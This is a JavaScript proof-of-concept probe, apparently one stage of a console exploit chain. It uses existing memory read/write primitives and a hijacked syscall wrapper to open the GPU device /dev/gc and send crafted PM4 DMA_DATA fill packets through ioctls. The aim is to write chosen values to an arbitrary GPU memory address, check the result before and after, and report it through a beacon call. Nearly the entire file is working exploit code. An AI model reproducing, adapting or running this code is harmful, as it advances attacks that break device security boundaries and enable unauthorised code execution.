// probe352 — shader-free GPU write via PACKET3_DMA_DATA (0xc0055000) fill form.
// Packet: {hdr, ctrl=0xa0000000, value, src_hi, dst_lo, dst_hi, cmd}
//   block[3] is forced -> it becomes the fill *value*: (v & 0xfffff)|0x01000000
//   we choose v=0x000A5A5A so the fill dword is 0x010A5A5A (bytes 5A5A0A01)
// Target: 0xf800144000 (ring + 0x100000, mapped and cold; probe348 read 0).
// Sequence: read before -> DMA fill 0x1000 bytes -> read after.
//   after=0x010A5A5A -> GPU memory write achieved (fill engine).
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
const TGT_LO = 0x00144000, TGT_HI = 0x000000f8;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let before = 0, after = 0, w = -2, clw = -2, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function readBlock() {
  zero(F);
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002); // TC/L2 -> reg
  write32(F + 0x10, TGT_LO);
  write32(F + 0x14, TGT_HI);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function fillBlock() {
  zero(F);
  write32(F + 0x30, 0x80000000); // block0 NOP
  write32(F + 0x34, 0xc0055000); // block1 DMA_DATA count=5 (7 dw)
  write32(F + 0x38, 0xa0000000); // block2 ctrl (fill)
  write32(F + 0x3c, 0x000a5a5a); // block3 forced -> value 0x010A5A5A
  write32(F + 0x04, 0x00000000); // block4 src_hi
  write32(F + 0x08, TGT_LO);     // block5 dst_lo
  write32(F + 0x0c, TGT_HI);     // block6 dst_hi
  write32(F + 0x10, 0x04001000); // block7 cmd: 0x1000 bytes fill
  write32(F + 0x14, 0xc0016900); // block8 SET_CONTEXT_REG hdr (absorbs block10)
  write32(F + 0x18, 0x00000323); // block9 CB_COLOR0_CLEAR_WORD0
  write32(F + 0x1c, 0x000a5a5a); // block10 forced -> value 0x010A5A5A
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 7;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { readBlock(); return [FR('read0'), CL('close0'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) return [RD('out0'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 3) { fillBlock(); return [FR('fill'), CL('closeF'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) return [{ address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 5) { readBlock(); return [FR('read1'), CL('close1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  return [RD('out1'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) return false;
  if (R === 2) { before = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 3) { w = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); clw = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2])); return false; }
  if (R === 4) return false;
  if (R === 5) return false;
  after = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P352', `fd=${fd}|before=${h(before)}|fill=${w},${clw}|after=${h(after)}|e${e}`);
}
